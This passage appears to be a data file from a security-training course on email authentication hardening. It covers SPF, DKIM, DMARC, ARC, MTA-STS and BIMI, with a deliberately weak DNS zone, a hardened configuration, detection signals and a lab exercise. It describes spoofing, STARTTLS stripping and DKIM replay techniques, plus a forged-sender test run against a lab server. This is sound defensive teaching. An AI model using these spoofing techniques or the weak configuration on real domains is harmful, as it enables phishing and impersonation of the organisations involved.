          "`v=spf1 ip4:198.51.100.10/32 include:_spf.google.com -all` authorizes sending IPs for `MAIL FROM`, while DKIM signs `From:To:Subject:Date` plus the body hash verified at `s2026._domainkey.example.org`.",
      },
      {
        title: "DMARC Alignment & Enforcement (p=none -> quarantine -> reject)",
        explanation:
          "Attackers used to pass SPF and DKIM using their own throwaway domain while forging the user-visible `Header.From` address. DMARC closes this gap by requiring Identifier Alignment: at least one passing protocol (SPF's Return-Path or DKIM's `d=` domain) must match the visible `From:` domain before `p=reject` blocks unauthenticated mail.",
        keyMechanism:
          "DMARC binds cryptographic/IP verification directly to the exact domain displayed in the recipient's inbox and emits daily XML aggregate reports (`rua=`).",
        example:
          "An attacker sends `MAIL FROM: bounce@evil.test` (passing SPF for `evil.test`) with visible `Header.From: ceo@example.org`; DMARC flags the alignment mismatch (`spf=pass`, `dmarc=fail`) and drops it under `p=reject`.",
      },
      {
        title: "ARC (Authenticated Received Chain) for Mailing Lists & Forwarders",
        explanation:
          "Legitimate mailing lists and auto-forwarders break SPF (because their relay IP is unauthorized) and break DKIM (by adding footer text or `[List]` subject tags), causing `p=reject` to drop valid mail. ARC appends a cryptographic chain of `ARC-Authentication-Results`, `ARC-Message-Signature`, and `ARC-Seal` headers so downstream receivers can trust the original pre-modification verification.",
        keyMechanism:
          "Cryptographic sealing across intermediate hops lets receivers verify whether a trusted intermediary originally observed passing DMARC before modifying the message.",
        example:
          "When `alumni-list@uni.edu` prepends `[Alumni]` to `Subject:` (breaking DKIM) and relays from its own IP (breaking SPF), its `ARC-Seal: i=1; cv=none` plus `ARC-Authentication-Results: dmarc=pass` lets Gmail honor the original pass.",
      },
      {
        title: "MTA-STS, TLS-RPT & BIMI",
        explanation:
          "Opportunistic STARTTLS fails silently if an active attacker strips the `250-STARTTLS` capability banner. MTA-STS publishes a DNS TXT signal plus an HTTPS policy file (`/.well-known/mta-sts.txt`) requiring valid PKI-trusted TLS (`mode: enforce`), paired with TLS-RPT (`_smtp._tls`) reporting failures. Once DMARC reaches enforcement (`p=quarantine` at 100% or `p=reject`), BIMI displays a verified SVG logo backed by a Verified Mark Certificate (VMC) or Common Mark Certificate (CMC).",
        keyMechanism:
          "Fetching MTA-STS policy over HTTPS out-of-band prevents on-path SMTP attackers from downgrading connections to cleartext.",
        example:
          "An on-path attacker strips `250-STARTTLS`, yet the sender cached `mode: enforce` from `https://mta-sts.example.org/.well-known/mta-sts.txt`, aborts cleartext delivery, and emails a JSON failure report to `tls-rpt@example.org`.",
      },
    ],
    practicalExample: {
      title: "Auditing and Enforcing Full-Stack Email Auth (DMARC p=reject + MTA-STS + BIMI)",
      scenario:
        "An enterprise finishes migrating off `p=none` monitoring, tightens SPF lookup counts under the 10-lookup limit, enforces DMARC `p=reject` with `sp=reject` for subdomains, and adds MTA-STS + TLS-RPT + BIMI records.",
      vulnerableOrAttack: {
        language: "plaintext",
        filename: "email-weak-dns.zone",
        code: `; Vulnerable email DNS posture:
; 1. SPF uses +all or ?all neutral, or exceeds 10 DNS lookups causing PermError
@ IN TXT "v=spf1 include:spf1.vendor.com include:spf2.vendor.com include:_spf.google.com ?all"
; 2. DMARC sits permanently at p=none (monitoring only - spoofed CEO BEC delivers to inbox!)
_dmarc IN TXT "v=DMARC1; p=none; rua=mailto:dmarc@example.org"
; 3. No MTA-STS or TLS-RPT -> active network attacker strips STARTTLS in transit`,
        annotation:
          "Permissive SPF (?all), monitoring-only DMARC (p=none), and missing MTA-STS allow direct CEO/brand spoofing and silent STARTTLS downgrade interception.",
      },
      hardenedOrDefense: {
        language: "json",
        filename: "email-hardened-stack.json",
        code: `{
  "dns_txt_records": {
    "example.org": "v=spf1 ip4:198.51.100.10/32 include:_spf.google.com -all",
    "s2026._domainkey.example.org": "v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA...",
    "_dmarc.example.org": "v=DMARC1; p=reject; sp=reject; adkim=s; aspf=r; pct=100; rua=mailto:dmarc-agg@example.org",
    "_mta-sts.example.org": "v=STSv1; id=2026120701",
    "_smtp._tls.example.org": "v=TLSRPTv1; rua=mailto:tls-rpt@example.org",
    "default._bimi.example.org": "v=BIMI1; l=https://example.org/brand/logo.svg; a=https://example.org/brand/vmc.pem"
  },
  "https_mta_sts_policy": {
    "url": "https://mta-sts.example.org/.well-known/mta-sts.txt",
    "body": "version: STSv1\\nmode: enforce\\nmx: aspmx.l.google.com\\nmx: *.aspmx.l.google.com\\nmax_age: 604800"
  }
}`,
        annotation:
          "Hardens SPF with `-all`, enforces strict DKIM alignment and `p=reject; sp=reject` DMARC, mandates verified TLS via MTA-STS (`mode: enforce`), enables TLS-RPT, and attaches a VMC-backed BIMI record.",
      },
      walkthrough: [
        "Inventory every legitimate sender (marketing SaaS, ticketing, CRM) via DMARC `p=none` XML reports (`rua`) before turning on enforcement.",
        "Assign dedicated DKIM selectors (`s2026._domainkey`) with 2048-bit keys per sender and flatten/prune SPF includes so total recursive DNS lookups stay strictly <= 10.",
        "Transition DMARC from `p=none` to `p=quarantine` and finally `p=reject; sp=reject` (remembering non-sending parked domains also need `v=spf1 -all` and `v=DMARC1; p=reject`).",
        "Host the HTTPS `mta-sts.txt` policy with `mode: testing` first, verify zero errors in `_smtp._tls` TLS-RPT reports, and switch to `mode: enforce`.",
      ],
    },
    caveats: [
      {
        title: "Exceeding the SPF 10-DNS-Lookup Limit Triggers Immediate PermError",
        detail:
          "Nested `include`, `a`, `mx`, `ptr`, and `exists` mechanisms plus the `redirect` modifier all count toward RFC 7208's 10-lookup limit (alongside a 2-void-lookup limit). Adding one extra marketing SaaS include can exceed 10 lookups, causing receivers to fail SPF for all corporate email.",
        example:
          "Chaining `include:_spf.google.com` (3 lookups), `include:spf.protection.outlook.com` (2), `include:mailgun.org` (3), and `include:mktg.vendor.com` (3) totals 11 lookups, flipping SPF to `PermError` for all outbound corporate mail.",
      },
      {
        title: "Parked & Non-Mail Domains Need Explicit Reject Records Too",
        detail:
          "Lookalike domains or corporate domains that only host web apps will be spoofed by attackers if they lack DNS email records. Always publish `v=spf1 -all` and `v=DMARC1; p=reject;` on every non-sending domain.",
        example:
          "A company owns `example-holdings.com` solely for a web redirect and leaves email DNS blank; attackers spoof `billing@example-holdings.com` freely until `v=spf1 -all` and `v=DMARC1; p=reject;` are published.",
      },
      {
        title: "Subdomain Spoofing Bypasses `p=reject` If `sp=` Is Omitted or Overridden",
        detail:
          "Attackers spoof `hr@mail-alerts.example.org` if a subdomain inherits relaxed settings or explicitly sets a weaker DMARC policy; explicitly enforce `sp=reject` and audit delegated DNS subdomains.",
        example:
          "With `_dmarc.example.org` configured as `p=reject; sp=none`, attackers deliver spoofed `hr@payroll.example.org` messages straight to customer inboxes because subdomains inherit `none` instead of `reject`.",
      },
    ],
    edgeCases: [
      {
        title: "DMARC p=reject + ARC Forwarding + BIMI VMC Interaction",
        scenario:
          "When `p=reject` is active, a corporate partner forwarding your email through an alumnus listserv modifies the subject line (breaking DKIM) and resends from the listserv IP (breaking SPF). Meanwhile, BIMI requires a compliant SVG Tiny P/S logo and a valid VMC signed by a recognized authority.",
        mitigation:
          "Ensure intermediate mail relays support ARC signing (RFC 8617) and configure receiving gateways to honor ARC chains only from explicitly trusted forwarding peers; for BIMI, validate `p=quarantine; pct=100` or `p=reject` (with `sp=reject`) and verify the VMC PEM chain via `openssl x509` before publishing.",
        example:
          "Under `p=reject`, forwarded mail from an untrusted relay lacking a valid `ARC-Seal` bounces, while a BIMI SVG missing `baseProfile=\"tiny-ps\"` or paired with `p=none` silently hides the brand logo in Gmail and Apple Mail.",
      },
      {
        title: "MTA-STS Cache Staleness & MX Hostname Mismatches",
        scenario:
          "During an emergency MX migration, senders cache the previous `mta-sts.txt` policy for up to `max_age` seconds (e.g., 14 days) and reject deliveries to the new MX hostname if not pre-listed.",
        mitigation:
          "Lower `max_age` to 3600 seconds days ahead of MX migrations, include both old and new MX patterns in `mta-sts.txt` during the transition, and increment the DNS `_mta-sts` `id=` timestamp.",
        example:
          "Cutting over MX to `mail.newprovider.net` while senders still cache `max_age: 1209600` listing only `*.aspmx.l.google.com` makes external MTAs defer and bounce inbound mail for up to 14 days.",
      },
      {
        title: "DKIM Replay Attack via Weakly Scoped Signatures (`l=` Tag or Missing Headers)",
        scenario:
          "If a DKIM signer omits critical headers like `Subject`, `To`, or `Date` from the `h=` list, or uses the body length `l=` tag, an attacker can take one validly signed spam-free email and append malicious HTML or alter the subject without invalidating the DKIM signature.",
        mitigation:
          "Never use the `l=` body-length tag, always sign `From:To:Subject:Date:Message-ID:MIME-Version:Content-Type` (and duplicate key headers to prevent header-injection smuggling), and rotate DKIM selectors regularly.",
        example:
          "A newsletter signed with `l=1200` (body length) or omitting `Subject` from `h=` lets a spammer copy one real email, append a phishing invoice after byte 1200, and replay it with `dkim=pass`.",
      },
    ],
    detection: [
      {
        source: "DMARC aggregate reports (RUA XML)",
        signal:
          "Sudden rise in SPF/DKIM alignment failures from unauthorized IPs indicating active domain spoofing, or failures from a newly onboarded SaaS sender missing DKIM/SPF configuration.",
        example:
          "DMARC RUA XML record: `<source_ip>198.51.100.77</source_ip><count>840</count><disposition>reject</disposition><dkim>fail</dkim><spf>fail</spf><header_from>example.org</header_from>`.",
      },
      {
        source: "SMTP TLS-RPT reports (_smtp._tls JSON)",
        signal:
          "Non-zero failure counts for `starttls-not-supported`, `certificate-expired`, or `sts-policy-invalid`, signaling STARTTLS downgrade interference or MX certificate drift.",
        example:
          "TLS-RPT JSON: `{\"result-type\":\"starttls-not-supported\",\"sending-mta-ip\":\"209.85.220.41\",\"receiving-mx-hostname\":\"mx1.example.org\",\"failed-session-count\":19}`.",
      },
      {
        source: "Authoritative DNS & MTA-STS configuration monitoring",
        signal:
          "SPF lookup count exceeding 10 (`PermError`), DMARC drifting away from `p=reject`, missing parked-domain reject records, or an unreachable `/.well-known/mta-sts.txt` policy.",
        example:
          "Monitor alert: `checkdmarc example.org -> SPFError: 11 DNS lookups (max 10)` or `HTTP 503` fetching `https://mta-sts.example.org/.well-known/mta-sts.txt`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Audit your own or a lab domain's complete email stack using `dig`, `checkdmarc`, and OpenSSL, then parse a sample DMARC RUA XML report and validate an MTA-STS `.well-known/mta-sts.txt` endpoint.",
      tools: ["dig", "checkdmarc", "openssl", "swaks"],
      verificationSteps: [
        "Run `checkdmarc example.org` and verify SPF lookup count is <= 10, DKIM uses >= 2048-bit RSA or Ed25519, and DMARC resolves `p=reject`.",
        "Fetch `https://mta-sts.example.org/.well-known/mta-sts.txt` with curl and verify valid TLS, `mode: enforce`, and matching MX records.",
        "Inspect an incoming forwarded message header (`Authentication-Results` and `ARC-Seal`) to confirm how ARC preserves original pass status.",
        "Send a forged-`From:` test message to a local lab MTA with `swaks` before and after publishing DMARC `p=reject` and confirm the hardened gateway rejects the unaligned message.",
      ],
    },
    relatedIds: [54, 92, 93, 121],
  },
];
